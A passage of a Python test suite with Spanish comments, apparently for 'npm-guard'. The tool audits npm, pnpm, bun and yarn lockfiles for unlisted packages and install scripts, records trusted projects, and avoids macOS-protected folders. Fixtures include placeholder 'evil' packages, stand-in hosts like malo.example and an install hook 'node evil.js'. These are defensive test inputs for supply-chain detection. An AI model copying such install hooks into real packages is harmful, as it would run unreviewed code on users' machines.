                     "catalogs: {a: 1}\n", "overrides: {dep=1}\n", "overrides: {dep: 1,#x\n  y: 1}\n",
                     "overrides: {dep: 1, dep: 2}\n"):
            with self.subTest(text=text):
                self.write("pnpm-workspace.yaml", text)
                self.assertTrue(any("pnpm-workspace.yaml" in one and "no se sabe qué corre" in one for one in self.code("pnpm")), self.code("pnpm"))

    def test_catalogs(self):
        importers = [("evil", "catalog:", "1.0.0"), ("x", "catalog:viejo", "1.0.0")]
        for version, wanted in (("1.0.0", []), ("1.0.5", [("evil", "1.0.5")])):
            self.pnpm(importers, ["evil@1.0.0", "x@1.0.0"])
            self.write("pnpm-workspace.yaml", f"catalog:\n  evil: {version}\ncatalogs:\n  viejo:\n    x: ^1\n")
            self.assertEqual(self.missing("pnpm"), wanted)
            self.write("bun.lock", {"workspaces": {"": {}}, "packages": {name: [f"{name}@1.0.0", "", {}, "x"] for name in ("evil", "x")}})
            self.write("package.json", {"dependencies": {"evil": "catalog:", "x": "catalog:viejo"},
                                        "workspaces": {"catalog": {"evil": version}, "catalogs": {"viejo": {"x": "^1"}}}})
            self.assertEqual(self.missing("bun"), wanted)
        self.write("package.json", {"dependencies": {"evil": "catalog:"}, "workspaces": {"catalog": {"evil": 1}}})
        self.assertEqual(self.missing("bun"), [("evil", "catalog:")])  # un número no pide nada
        self.pnpm(importers, ["evil@1.0.0", "x@1.0.0"])
        self.write("pnpm-workspace.yaml", "catalog:\n  x: 1\n")
        self.assertEqual(self.missing("pnpm"), [("evil", "catalog:"), ("x", "catalog:viejo")])  # no se sabe qué piden

    def test_first_document_of_pnpm(self):
        """Ahí está el pnpm que pide el proyecto. Lo que diga de los demás no vale: pnpm los busca en el segundo."""
        self.pnpm([("evil", "^1.0.0", "1.0.0")], ["evil@1.0.0"])
        full = (self.root / "pnpm-lock.yaml").read_text()
        empty = "lockfileVersion: '9.0'\nimporters:\n  .: {}\n"
        for first, second, wanted in ((empty, full, []), (full, empty, [("evil", "^1.0.0")])):
            self.write("pnpm-lock.yaml", f"---\n{first}\n---\n{second}")
            self.assertEqual(self.missing("pnpm"), wanted)

    def test_what_the_lock_of_pnpm_names_and_does_not_bring(self):
        self.pnpm([("good", "^1", "1.0.0"), ("x", "^1", "1.0.0")], ["good@1.0.0"])
        with open(self.root / "pnpm-lock.yaml", "a") as file:
            file.write("snapshots:\n  good@1.0.0:\n    dependencies:\n      evil: 1.0.5\n      otro: evil@1.0.6\n")
        self.assertEqual(self.missing("pnpm"), [("x", "^1"), ("evil", "1.0.5"), ("otro", "npm:evil@1.0.6")])

    def test_lock_that_bun_does_not_use(self):
        """Si a un paquete de la lista le falta algo, bun la hace otra vez."""
        self.write("package.json", {"dependencies": {"good": "^1"}})
        entry = {"dependencies": {"evil": "1.0.5"}}
        self.write("bun.lock", {"workspaces": {"": {}}, "packages": {"good": ["good@1.0.0", "", entry, "x"]}})
        self.assertEqual(self.missing("bun"), [("good", "^1")])
        self.assertRegex(self.open("bun").doubts()[0], "bun no la usa")
        for group in ("optionalDependencies", "peerDependencies"):
            self.write("bun.lock", {"workspaces": {"": {}}, "packages": {"good": ["good@1.0.0", "", {group: {"evil": "1.0.5"}}, "x"]}})
            self.assertEqual((self.missing("bun"), self.open("bun").doubts()), ([], []))
        self.write("bun.lock", {"workspaces": {"": {}}, "packages": {  # si está y no cumple, bun usa ese
            "good": ["good@1.0.0", "", {"dependencies": {"evil": "1.0.5"}}, "x"], "evil": ["evil@1.0.0", "", {}, "x"]}})
        self.assertEqual((self.missing("bun"), self.open("bun").doubts()), ([], []))

    def test_lock_that_is_not_the_one_that_counts(self):
        for manager, name, text in (
            ("npm", ".npmrc", "package-lock=false\n"), ("npm", ".npmrc", "package-lock=null\n"), ("npm", ".npmrc", "shrinkwrap=false\n"),
            ("npm", ".npmrc", '"package-lock"=false\n'), ("npm", ".npmrc", "package-lock[]=false\n"),
            ("pnpm", "pnpm-workspace.yaml", "lockfile: false\n"), ("pnpm", "pnpm-workspace.yaml", "lockfileDir: ./otra\n"),
            ("pnpm", "pnpm-workspace.yaml", "sharedWorkspaceLockfile: false\n"), ("pnpm", "pnpm-workspace.yaml", "gitBranchLockfile: true\n"),
            *(("pnpm", "pnpm-workspace.yaml", f"lockfile: {value}\n") for value in (
                "{format: v10}", "{format: }", "{format: v13, x: y}", "{formato: v13}", "[format, v13]",
                "\n  format: v13\n  integrityTarget: tar", "\n  format:\n    v13: x", "{}", "v13",
                "{format: v13#x}", "{format: v13#x y, z: w}", "\n  format: v13#x", "\n  format=v13", "{format=v13}",
                "\n  format = v13")),
            ("pnpm", "pnpm-workspace.yaml", "lockfileDir: {format: v13}\n"), ("npm", ".npmrc", "package-lock=format: v13\n"),
            ("bun", "bunfig.toml", '[install.lockfile]\npath = "otra.lock"\n'), ("bun", "bunfig.toml", '[install]\nlockfile = {savePath = "x"}\n'),
        ):
            with self.subTest(manager=manager, text=text):
                self.pnpm([("evil", "^1.0.0", "1.0.0")], ["evil@1.0.0"])
                self.npm({"node_modules/evil": self.LOCKED}, dependencies={"evil": "^1.0.0"})
                self.write("bun.lock", {"workspaces": {"": {}}, "packages": {"evil": ["evil@1.0.0", "", {}, "x"]}})
                self.assertEqual((self.missing(manager), self.open(manager).doubts()), ([], []))
                self.write(name, text)
                self.assertEqual(self.missing(manager), [("evil", "^1.0.0")])
                self.assertRegex(self.open(manager).doubts()[0], f"^{manager} no va a usar .*, por {name} \\(")
                (self.root / name).unlink()
        for manager, name, text in (
            ("npm", ".npmrc", "package-lock=true\nshrinkwrap\n"), ("pnpm", "pnpm-workspace.yaml", "lockfile: true\nsharedWorkspaceLockfile: true\n"),
            *(("pnpm", "pnpm-workspace.yaml", f"lockfile: {value}\n") for value in (  # solo dice cómo escribirla
                "{format: v9}", "{format: v13}", "\n  format: v13", "\n  'format': \"v13\"  # nota", "{format: v13} # nota",
                '{"format":"v13"}')),
            ("bun", "bunfig.toml", '[install.lockfile]\nprint = "yarn"\nsave = false\n'), ("bun", "bunfig.toml", "[install]\nlockfile = {save = false}\n"),
        ):
            self.write(name, text)
            self.assertEqual((self.missing(manager), self.open(manager).doubts()), ([], []), text)

    def test_list_that_is_only_in_a_member(self):
        self.write("package.json", {"workspaces": ["app"]})
        self.write("app/package.json", "{}")
        self.write("app/package-lock.json", {"lockfileVersion": 3, "packages": {}})
        self.assertEqual(self.open(folder="app").doubts(), ["no hay package-lock.json en la raíz: no se sabe qué más se instala"])
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {}})
        self.assertEqual(self.open(folder="app").doubts(), [])

    def test_lock_that_does_not_say_everything(self):
        self.npm({"node_modules/a": {**self.LOCKED, "hasShrinkwrap": True}}, dependencies={"a": "^1"})
        self.assertEqual(self.open().doubts(), ["1 paquete trae su propia lista, que no se revisó"])
        self.write("package-lock.json", {"lockfileVersion": 1, "dependencies": {"a": self.LOCKED}})
        self.assertRegex(self.open().doubts()[0], "^package-lock.json es de una versión vieja de npm")
        self.assertEqual(self.missing(), [])

    def test_folder_that_is_a_package_of_the_lock(self):
        """Una carpeta cumple con lo que dice su package.json, no con lo que dice la lista."""
        self.write("w/package.json", {"name": "evil", "version": "1.0.0"})
        for spec, wanted in (("^1.0.0", []), ("*", []), ("^1.0.4", [("evil", "^1.0.4")])):
            self.npm({"node_modules/evil": {"resolved": "w", "link": True}, "w": {"version": "1.0.5"}}, dependencies={"evil": spec})
            self.assertEqual(self.missing(), wanted)

    def test_what_a_folder_asks_for(self):
        """npm instala lo que usa una carpeta que está dentro del proyecto, también para desarrollar. De otra, nada."""
        for place, wanted in (("dentro", [("a", "1"), ("b", "1")]), ("../fuera", [])):
            self.write(f"{place}/package.json", {"dependencies": {"a": "1"}, "devDependencies": {"b": "1"}})
            self.write("package.json", {"dependencies": {"x": f"file:{place}"}})
            self.assertEqual(self.missing(), wanted)
        self.write("package.json", {"dependencies": {"x": "file:dentro"}})
        self.assertEqual(self.missing("bun"), [("a", "1")])

    def test_ordinary_list_has_everything(self):
        entries = {
            "node_modules/a": {**self.LOCKED, "dependencies": {"b": "^1.0.0 || ^2.0.0", "c": ">= 1.0", "d": "~> 1"}, "optionalDependencies": {"e": "1.x"},
                               "peerDependencies": {"react": ">=16 <20", "falta": "*"}, "peerDependenciesMeta": {"falta": {"optional": True}}},
            "node_modules/a/node_modules/b": {"version": "2.1.0"}, "node_modules/b": {"version": "3.0.0"}, "node_modules/c": {"version": "4.0.0"},
            "node_modules/d": {"version": "1.9.0"}, "node_modules/e": {"version": "1.2.3", "optional": True},
            "node_modules/react": {"version": "18.3.1"}, "node_modules/w": {"resolved": "packages/w", "link": True},
            "packages/w": {"name": "w", "version": "0.0.0"}, "node_modules/g": {"version": "1.0.0", "resolved": "git+ssh://git@github.com/u/r.git#abc"},
            "node_modules/t": {"version": "1.0.0", "resolved": "https://x.example/t.tgz"}, "node_modules/pre": {"version": "5.0.0-rc.1"},
        }
        self.write("packages/w/package.json", {"name": "w", "version": "0.0.0", "dependencies": {"a": "^1", "b": "3"}})
        self.npm(entries, workspaces=["packages/*"], dependencies={
            "a": "^1.0.0", "b": "3", "react": "18.3.1", "w": "*", "g": "github:u/r", "t": "https://x.example/t.tgz", "pre": "*"})
        opened = self.open()
        self.assertEqual((opened.unlisted(), opened.doubts()), ([], []))
        self.assertEqual(self.code(), ["vienen de git, y npm puede correr su código sin que lo permitas: 1 (github.com/u/r)"])


class TrustedTest(ProjectCase):
    def setUp(self):
        super().setUp()
        self.data = self.home / "datos"
        self.one, self.two = Fact("code", "a", "1" * 16), Fact("code", "b", "2" * 16)

    def trusted(self):
        return Trusted(Store(str(self.data)))

    def read(self):
        return json.loads((self.data / "projects.json").read_text())

    def test_what_was_trusted_stays(self):
        root = str(self.root)
        self.assertFalse(self.trusted().is_known(root))
        self.trusted().add(root, [self.one])
        again = self.trusted()
        self.assertTrue(again.is_known(root))
        self.assertEqual(again.changed(root, [self.one]), [])
        self.assertEqual(again.changed(root, [self.one, self.two]), [self.two])
        self.assertEqual(again.changed(root, []), [])
        again.add(root, [self.two])
        self.assertEqual(self.trusted().changed(root, [self.one, self.two]), [])  # volver a una rama anterior no pregunta otra vez
        entry = self.read()["projects"][root]
        self.assertEqual(sorted(entry), ["at", "born", "digest", "ino", "seals"])
        self.assertEqual(entry["digest"], digest([self.two]))
        self.assertEqual(self.read()["version"], 1)

    def test_two_terminals_at_once(self):
        self.write("a/x")
        one, two = self.trusted(), self.trusted()
        one.add(str(self.root), [self.one])
        two.add(str(self.root / "a"), [self.two])
        self.assertEqual(len(self.read()["projects"]), 2)

    def test_another_clone_in_the_same_place(self):
        root = str(self.root)
        self.trusted().add(root, [self.one])
        self.root.rename(self.home / "otro")
        self.root.mkdir()
        again = self.trusted()
        self.assertFalse(again.is_known(root))
        self.assertEqual(again.changed(root, [self.one]), [self.one])
        again.add(root, [])
        self.assertEqual(self.read()["projects"][root]["seals"], [ALREADY])

    def test_what_was_not_told_of_node_modules_is_told_later(self):
        """Con --ignore-scripts no se dice."""
        root, line = str(self.root), Fact("code", "x", ALREADY)
        self.trusted().add(root, [self.one, line], False)
        self.assertEqual(self.trusted().changed(root, [self.one, line]), [line])
        self.assertFalse(self.trusted().was_told(root))
        self.trusted().add(root, [self.one, line])
        self.trusted().add(root, [self.two], False)  # ya se dijo una vez
        self.assertEqual(self.trusted().changed(root, [self.one, line]), [])
        self.assertTrue(self.trusted().was_told(root))

    def test_project_that_had_nothing_in_node_modules(self):
        """Queda anotado aparte de la confianza: el proyecto sigue siendo nuevo."""
        root, line = str(self.root), Fact("code", "x", ALREADY)
        self.trusted().add_empty(root, False)
        again = self.trusted()
        self.assertEqual((again.is_known(root), again.was_told(root)), (False, True))
        self.assertEqual(again.changed(root, [self.one, line]), [self.one])
        again.add(root, [self.one], False)
        self.assertEqual(sorted(self.read()["projects"][root]), ["at", "born", "digest", "ino", "seals"])
        self.assertEqual((again.is_known(root), again.was_told(root)), (True, True))
        self.trusted().add(root, [self.two])
        self.trusted().add_empty(root, False)  # no quita la confianza
        self.assertEqual(self.trusted().is_known(root), True)
        self.assertEqual(self.trusted().changed(root, [self.one, self.two, line]), [])
        self.trusted().add_empty(str(self.write("a/x").parent), False)
        self.root.joinpath("a").rename(self.root / "b")
        self.root.joinpath("a").mkdir()  # otra carpeta en el mismo lugar
        self.assertFalse(self.trusted().was_told(str(self.root / "a")))

    def test_new_project_that_was_trusted_with_ignore_scripts(self):
        root = str(self.root)
        self.trusted().add(root, [self.one], False)
        self.trusted().add_empty(root, False)
        self.assertEqual((self.trusted().is_known(root), self.trusted().was_told(root)), (True, True))

    def test_what_was_empty_does_not_replace_what_was_trusted(self):
        names = [str(self.write(f"{name}/x").parent) for name in ("a", "b", "c", "d")]
        with mock.patch.object(trusted, "MAX_TRUSTED", 3), mock.patch.object(trusted.time, "time", side_effect=range(100, 200)):
            self.trusted().add(names[0], [self.one])
            for name in names[1:]:
                self.trusted().add_empty(name, False)
            self.assertEqual(sorted(self.read()["projects"]), [names[0], *names[2:]])
            for name in names[:3]:
                self.trusted().add(name, [self.one])
            self.trusted().add_empty(names[3], False)
            self.assertEqual(sorted(self.read()["projects"]), names[:3])
        (self.data / "projects.json").write_text("{")
        with self.assertRaises(StoreError):
            self.trusted().add_empty(names[0], False)
        self.assertEqual((self.data / "projects.json").read_text(), "{")  # la próxima vez dice que está dañada

    def test_damaged_list(self):
        root = str(self.root)
        self.trusted().add(root, [self.one])
        good = self.read()
        many = [json.dumps({**good, "projects": {f"/{number}": good["projects"][root] for number in range(count)}})
                for count in (trusted.MAX_TRUSTED, trusted.MAX_TRUSTED + 1)]
        (self.data / "projects.json").write_text(many[0])  # los que npm-guard puede escribir
        self.assertEqual((self.trusted().problem, len(self.trusted().listed())), ("", 500))
        for content in (
            many[1], "", "{", "[]", "{}", '{"version": 2, "projects": {}}', '{"version": 1, "projects": []}', "[" * 100_000,
            json.dumps({**good, "projects": {root: 3}}), json.dumps({**good, "projects": {root: {**good["projects"][root], "seals": "1"}}}),
            json.dumps({**good, "projects": {root: {**good["projects"][root], "seals": [[]]}}}), " " * 1024 * 1024 + json.dumps(good),
            # Lo que npm-guard no escribe: una fecha que no se puede mostrar, y rutas que no son de ninguna carpeta
            *(json.dumps({**good, "projects": {root: {**good["projects"][root], "at": at}}}) for at in (-1, 10 ** 400)),
            *(json.dumps({**good, "projects": {**good["projects"], odd: good["projects"][root]}})
              for odd in ("", "proyecto", "~/proyecto", root + "\0", root + "/\ud800", "/" + "x" * 1024)),
        ):
            with self.subTest(content=content[:60]):
                (self.data / "projects.json").write_text(content)
                again = self.trusted()
                self.assertFalse(again.is_known(root))
                self.assertTrue(again.problem)
                self.assertEqual(again.listed(), [])
                with self.assertRaises(StoreError):
                    again.forget(root)
                self.assertEqual((self.data / "projects.json").read_text(), content)
                again.add(root, [self.one])
                self.assertTrue(self.trusted().is_known(root))
        (self.data / "projects.json").unlink()
        (self.data / "projects.json").symlink_to(self.home / "x")
        self.assertTrue(self.trusted().problem)
        self.assertEqual(self.trusted().is_known(root), False)

    def test_limits(self):
        with mock.patch.object(trusted, "MAX_TRUSTED", 3), mock.patch.object(trusted.time, "time", side_effect=range(100, 200)):
            for number in range(5):
                self.write(f"{number}/x")
                self.trusted().add(str(self.root / str(number)), [self.one])
        self.assertEqual([Path(one).name for one in self.read()["projects"]], ["2", "3", "4"])
        many = [Fact("code", "", f"{number:016x}") for number in range(20_000)]
        for number in range(4):
            self.trusted().add(str(self.root / str(number)), many)
        self.assertLess((self.data / "projects.json").stat().st_size, 1024 * 1024 + 1)
        self.assertTrue(self.trusted().is_known(str(self.root / "3")))
        self.assertFalse(self.trusted().is_known(str(self.root / "0")))

    # --- Verlos y quitarlos ---

    def test_list_has_only_what_the_person_trusted(self):
        self.assertEqual(self.trusted().listed(), [])
        names = [str(self.write(f"{name}/x").parent) for name in ("b", "a", "c", "nuevo")]
        with mock.patch.object(trusted.time, "time", side_effect=[100, 300, 300, 400, 500]):
            for name in names[:3]:
                self.trusted().add(name, [self.one])
            self.trusted().add_empty(names[3], True)
            self.assertEqual(self.trusted().listed(), [(names[1], 300), (names[2], 300), (names[0], 100)])
            self.trusted().add(names[0], [])  # la última vez que confió
        self.assertEqual([root for root, _ in self.trusted().listed()], [names[0], names[1], names[2]])

    def test_forget_removes_all_that_was_known(self):
        root, inside = str(self.root), str(self.write("a/x").parent)
        line = Fact("code", "x", ALREADY)
        self.trusted().add_empty(root, True)
        self.trusted().add(root, [self.one, line])
        self.trusted().add(inside, [self.two])
        before = self.read()["projects"][inside]
        self.assertTrue(self.trusted().was_told(root) and self.trusted().was_born(root))
        self.assertIs(self.trusted().forget(root), True)
        self.assertEqual(self.read(), {"version": 1, "projects": {inside: before}})
        again = self.trusted()
        self.assertEqual((again.is_known(root), again.was_told(root), again.was_born(root)), (False, False, False))
        self.assertEqual(again.changed(root, [self.one, line]), [self.one, line])
        self.assertIs(self.trusted().forget(root), False)
        self.assertIs(self.trusted().forget(inside + "/x"), False)  # ni una carpeta de adentro
        self.assertEqual(self.read()["projects"], {inside: before})

    def test_what_nobody_trusted_is_not_forgotten(self):
        root = str(self.root)
        self.trusted().add_empty(root, True)
        before = self.read()
        self.assertIs(self.trusted().forget(root), False)
        self.assertEqual(self.read(), before)

    def test_folder_that_is_gone_can_be_forgotten(self):
        gone = self.write("a/x").parent
        self.trusted().add(str(gone), [self.one])
        shutil.rmtree(gone)
        self.assertEqual([root for root, _ in self.trusted().listed()], [str(gone)])
        self.assertIs(self.trusted().forget(str(gone)), True)
        self.assertEqual(self.trusted().listed(), [])

    def test_forgetting_and_trusting_at_once_loses_nothing(self):
        names = [str(self.write(f"{number}/x").parent) for number in range(12)]
        for name in names[:6]:
            self.trusted().add(name, [self.one])
        opened = [self.trusted() for _ in names]  # todas leyeron la misma lista
        works = [threading.Thread(target=one.forget, args=(name,)) if name in names[:6]
                 else threading.Thread(target=one.add, args=(name, [self.one])) for one, name in zip(opened, names)]
        for work in works:
            work.start()
        for work in works:
            work.join()
        self.assertEqual(sorted(self.read()["projects"]), sorted(names[6:]))

    def test_list_that_another_terminal_put_right(self):
        root = str(self.root)
        self.trusted().add(root, [self.one])
        good = (self.data / "projects.json").read_text()
        (self.data / "projects.json").write_text("{")
        opened = self.trusted()
        (self.data / "projects.json").write_text(good)
        self.assertIs(opened.forget(root), True)

    def test_without_a_place_to_keep_the_list(self):
        self.assertEqual(Trusted(None).listed(), [])
        with self.assertRaises(StoreError):
            Trusted(None).forget(str(self.root))


class FollowTest(ProjectCase):
    """Si un proyecto sigue ahí, sin mirar en las carpetas que macOS protege."""

    CLOSED = ("Desktop", "Documents", "Downloads", "Library")

    def setUp(self):
        super().setUp()
        self.looked = []
        for name in ("stat", "lstat", "readlink", "scandir", "listdir", "open", "access"):
            patch = mock.patch.object(os, name, self.careful(getattr(os, name)))
            patch.start()
            self.addCleanup(patch.stop)

    def careful(self, real):
        """La misma, y falla con lo que hay en esas carpetas. Ni siquiera mira si están."""
        def look(path, *args, **options):
            if isinstance(path, (str, bytes, os.PathLike)):
                shown = os.fsdecode(path)
                self.looked.append(shown)
                parts = Path(shown).parts
                home = len(self.home.parts)
                if parts[:home] == self.home.parts and parts[home:home + 1] and parts[home].casefold() in map(str.casefold, self.CLOSED) \
                        or parts[1:2] == ("Volumes",):
                    raise AssertionError(f"miró {shown}")
            return real(path, *args, **options)
        return look

    def test_what_is_there(self):
        self.write("a/x")
        for path, wanted in ((self.root, False), (self.root / "a", False), ("/", False), (self.root / "b", True), (self.root / "b/c", True),
                             (self.root / "a/x", True), (self.root / "a/x/y", True)):
            with self.subTest(path=path):
                self.assertEqual(follow(str(path)), (str(path), wanted))
        self.assertTrue(self.looked)

    def test_links(self):
        self.write("a/b/x")
        for name, target, real, wanted in (
            ("uno", "a/b", "a/b", False), ("dos", str(self.root / "a"), "a", False), ("tres", "uno/../b", "a/b", False),
            ("roto", "nada", "nada", True), ("archivo", "a/b/x", "a/b/x", True),
        ):
            (self.root / name).symlink_to(target)
            with self.subTest(name=name):
                self.assertEqual(follow(str(self.root / name)), (str(self.root / real), wanted))
        self.assertEqual(follow(str(self.root / "dos/b")), (str(self.root / "a/b"), False))
        self.assertEqual(follow(str(self.root / "dos/z")), (str(self.root / "a/z"), True))
        (self.root / "vuelta").symlink_to("vuelta")
        self.assertIsNone(follow(str(self.root / "vuelta"))[1])

    def test_what_cannot_be_seen_is_not_gone(self):
        self.write("a/b/x")
        (self.root / "a").chmod(0)
        self.addCleanup((self.root / "a").chmod, 0o700)
        self.assertEqual(follow(str(self.root / "a/b")), (str(self.root / "a/b"), None))
        self.assertIsNone(follow(str(self.root / ("x" * 5000)))[1])
        for odd in ("\0", "\ud800"):
            self.assertIsNone(follow(str(self.root) + "/" + odd)[1])

    def test_protected_folders_are_never_looked_at(self):
        for name in self.CLOSED:
            (self.home / name).mkdir()
        self.assertRaises(AssertionError, os.stat, self.home / "Documents")  # la prueba se da cuenta
        for path in (*(self.home / name / inside for name in self.CLOSED for inside in ("", "a", "a/b")),
                     self.home / "documents/a", self.home / "DESKTOP", "/Volumes", "/Volumes/disco/a"):
            with self.subTest(path=path):
                self.assertEqual(follow(str(path)), (str(path), None))
        self.assertFalse([path for path in self.looked if "Documents/" in path])
        self.assertEqual(follow(str(self.home / "Documentos"))[1], True)  # otra carpeta
        self.assertEqual(follow(str(self.root / "Documents"))[1], True)  # solo las de la carpeta personal

    def test_protected_folders_behind_a_link(self):
        (self.home / "Documents").mkdir()
        self.write("a/x")
        inside = str(self.home / "Documents/a")
        for name, target in (("uno", inside), ("dos", "../Documents/a"), ("tres", "uno"), ("cuatro", "a/../../documents/a")):
            (self.root / name).symlink_to(target)
            with self.subTest(name=name):
                real, is_gone = follow(str(self.root / name))
                self.assertEqual((real.casefold(), is_gone), (inside.casefold(), None))
        (self.root / "arriba").symlink_to("../Documents")
        self.assertEqual(follow(str(self.root / "arriba/a/../b/")), (str(self.home / "Documents/b"), None))
        (self.root / "disco").symlink_to("/Volumes/disco")
        self.assertEqual(follow(str(self.root / "disco/a")), ("/Volumes/disco/a", None))

    def test_other_ways_to_write_a_path(self):
        """macOS llega a cualquier carpeta también por aquí."""
        for path in ("/System/Volumes/Data" + str(self.home / "Documents/a"), "/.vol/1/2", "/.nofollow/Users", "/.resolve/1/Users"):
            with self.subTest(path=path):
                self.assertEqual(follow(path), (path, None))

    def test_home_with_accents_or_behind_a_link(self):
        """Las tildes se escriben de dos formas, y para macOS son la misma carpeta."""
        for form, other in (("NFC", "NFD"), ("NFD", "NFC")):
            home = self.home / unicodedata.normalize(form, "Ñandú")
            home.mkdir(exist_ok=True)
            with self.subTest(form=form), mock.patch.dict(os.environ, {"HOME": str(home)}):
                path = str(self.home / unicodedata.normalize(other, "Ñandú") / "Documents/a")
                self.assertEqual(follow(path), (path, None))
        (self.home / "casa").symlink_to(self.home)
        with mock.patch.dict(os.environ, {"HOME": str(self.home / "casa")}):
            for path in (self.home / "Documents/a", self.home / "casa/Documents/a"):
                self.assertEqual(follow(str(path)), (str(self.home / "Documents/a"), None))


class YarnListTest(ProjectCase):
    """Lo que npm y bun toman de un yarn.lock de la versión 1."""

    def yarn(self, *entries):
        text = "# yarn lockfile v1\n\n"
        for key, version, address, *asks in entries:
            address = address or f"https://registry.yarnpkg.com/{key.partition('@')[0]}/-/{key.partition('@')[0]}-{version}.tgz"
            text += f'\n"{key}":\n  version "{version}"\n  resolved "{address}"\n' + "  dependencies:\n" * bool(asks)
            text += "".join(f'    {name} "{spec}"\n' for name, spec in asks)
        self.write("yarn.lock", text)

    def test_each_thing_is_looked_for_by_what_is_asked(self):
        commit = "a" * 40
        entries = [("a@^1", "1.0.0", "", ("f", "^1")),
                   ("b@npm:real@^2", "2.0.0", "https://registry.yarnpkg.com/real/-/real-2.0.0.tgz"),
                   ("c@github:u/r#main", "3.0.0", f"https://codeload.github.com/u/r/tar.gz/{commit}"),
                   ("d@latest", "4.0.0", ""), ("e@^2", "2.0.0", "")]
        asks = {"a": "^1", "b": "npm:real@^2", "c": "github:u/r#main", "d": "latest", "e": "^1"}
        self.yarn(*entries)
        for manager in ("npm", "bun"):
            self.write("package.json", {"dependencies": asks})
            self.assertEqual(self.open(manager).unlisted(), [("e", "^1"), ("f", "^1")])
            self.write("package.json", {"dependencies": asks, "overrides": {"f": "3.0.0", "e": "^2"}})
            self.assertEqual(self.open(manager).unlisted(), [("f", "3.0.0")])
        self.yarn(*entries, ("f@3.0.0", "3.0.0", ""))
        self.assertEqual(self.open().unlisted(), [])

    def test_folder_with_the_name_of_an_entry(self):
        """No es quien pide eso, y no vale lo que diga su package.json."""
        self.yarn(("a@^1", "1.0.0", "", ("f", "^1")))
        self.write("a@^1/package.json", {"name": "x"})
        self.write("package.json", {"dependencies": {"a": "^1"}, "workspaces": ["a@^1"]})
        self.assertIn(str(self.root / "a@^1"), self.open().manifests)
        self.assertEqual(self.open().unlisted(), [("f", "^1")])

    def test_links_that_are_already_there(self):
        """Sin su lista, npm los deja aunque haya un yarn.lock, y corre el código de esa carpeta."""
        self.write("package.json", {"dependencies": {"a": "^1"}})
        self.write("evil/package.json", {"scripts": {"install": "node evil.js"}})
        (self.root / "node_modules").mkdir()
        (self.root / "node_modules/x").symlink_to("../evil")
        self.yarn(("a@^1", "1.0.0", ""))
        self.assertEqual(self.code_but_packages(), ["evil: install → node evil.js"])
        listed = {"lockfileVersion": 3, "packages": {"node_modules/a": {"version": "1.0.0"}}}
        self.write("package-lock.json", listed)
        self.assertEqual(self.code_but_packages(), [])
        (self.root / "yarn.lock").unlink()
        self.assertEqual(self.code_but_packages(), [])
        (self.root / "yarn.lock").mkdir()  # si no puede abrirlo, npm tampoco usa la suya
        self.assertIn("evil: install → node evil.js", self.code_but_packages())
        (self.root / "yarn.lock").rmdir()
        (self.root / "package-lock.json").rename(self.root / "npm-shrinkwrap.json")  # npm 12 no la lee
        self.assertEqual(self.code_but_packages(), ["evil: install → node evil.js"])

    def test_folder_that_npm_takes_from_it(self):
        self.write("package.json", {"dependencies": {"a": "^1"}})
        self.write("evil/package.json", {"scripts": {"install": "node evil.js"}})
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {"node_modules/a": {"version": "1.0.0"}}})
        for address in ("file:./evil", "./evil"):
            self.yarn(("a@^1", "1.0.0", ""))
            self.assertAsksAgain("npm", lambda: self.yarn(("a@^1", "1.0.0", address)))
            self.assertEqual(self.code(), ["evil: install → node evil.js"])

    def test_seal_of_a_list_that_may_be_another(self):
        """Con bun es el de siempre, para no preguntar otra vez por lo que la persona ya aceptó. El de npm es otro: lo que se
        aceptó con uno no vale para el otro."""
        self.write("package.json", {"dependencies": {"a": "^1"}})
        self.write("npm-shrinkwrap.json", {"lockfileVersion": 3, "packages": {"node_modules/a": {"version": "1.0.0"}}})
        self.write("yarn.lock", "x")
        for manager, seal in (("bun", ("converted", "yarn.lock")), ("npm", ("converted", "npm", "yarn.lock"))):
            self.assertEqual([fact.seal for fact in self.facts(manager) if "puede usar yarn.lock" in fact.text],
                             [seals.seal_of(*seal)])

    def test_what_changes_in_yarn_lock_asks_again(self):
        """El sello dice qué es y de dónde sale, sin la contraseña de la dirección."""
        self.write("package.json", {"dependencies": {"a": "^1", "b": "^1"}})
        self.write("package-lock.json",
                   {"lockfileVersion": 3, "packages": {f"node_modules/{name}": {"version": "1.0.0"} for name in "ab"}})
        malo, git = "https://malo.example/a.tgz", "git+https://x:{}@x.example/r.git#{}"
        evil = "https://registry.yarnpkg.com/evil/-/evil-1.0.{}.tgz"
        for before, after, wanted in (
            ("", malo, True), (malo, "https://otro.example/a.tgz", True), (malo, evil.format(5), True),
            (evil.format(5), evil.format(6), True),
            (git.format("uno", "a" * 40), git.format("dos", "a" * 40), False),
            (git.format("uno", "a" * 40), git.format("uno", "b" * 40), True), (malo, malo, False),
        ):
            with self.subTest(before=before, after=after):
                self.yarn(("a@^1", "1.0.0", before))
                self.assertAsksAgain("npm", lambda: self.yarn(("a@^1", "1.0.0", after)), wanted)
        self.yarn(("a@^1", "1.0.0", malo))
        self.assertAsksAgain("npm", lambda: self.yarn(("a@^1", "1.0.0", malo), ("b@^1", "1.0.0", malo)))


YARN_1 = "# THIS IS AN AUTOGENERATED FILE. DO NOT EDIT THIS FILE DIRECTLY.\n# yarn lockfile v1\n\n\n"
YARN_4 = ('# This file is generated by running "yarn install" inside your project.\n'
          "# Manual changes might be lost - proceed with caution!\n\n__metadata:\n  version: {}\n  cacheKey: 10c0\n\n")
OWN = ("el proyecto trae su propio yarn: ese programa corre con cada orden, y no se puede comprobar que sea el oficial "
       "(.yarn/releases/yarn-{}.cjs)")
CACHE = "{} trae {} ya descargado{}: su contenido sale del proyecto, y npm-guard no lo comparó con el del registro"


def yarn_1(*entries):
    """Un yarn.lock de yarn 1. De cada paquete: sus claves, su versión, de dónde sale si no es del registro, y lo que pide."""
    found = []
    for keys, version, address, needs in ((*one, *("", {})[len(one) - 2:]) for one in entries):
        name = keys.split(", ")[0].rpartition("@")[0]
        address = address or f"https://registry.yarnpkg.com/{name}/-/{name.rpartition('/')[2]}-{version}.tgz#{'a' * 40}"
        lines = [", ".join(f'"{key}"' for key in keys.split(", ")) + ":", f'  version "{version}"', f'  resolved "{address}"']
        found.append("\n".join([*lines, *(["  dependencies:"] if needs else []),
                                *(f'    "{one}" "{spec}"' for one, spec in needs.items())]))
    return YARN_1 + "\n\n".join(found) + "\n"


def yarn_4(*entries, number=8):
    """Uno de yarn 2 o más nuevo. De cada paquete: sus claves, su versión, su dirección entera y lo que pide."""
    found = []
    for keys, version, resolution, needs in ((*one, *({},)[len(one) - 3:]) for one in entries):
        is_here = "@workspace:" in resolution
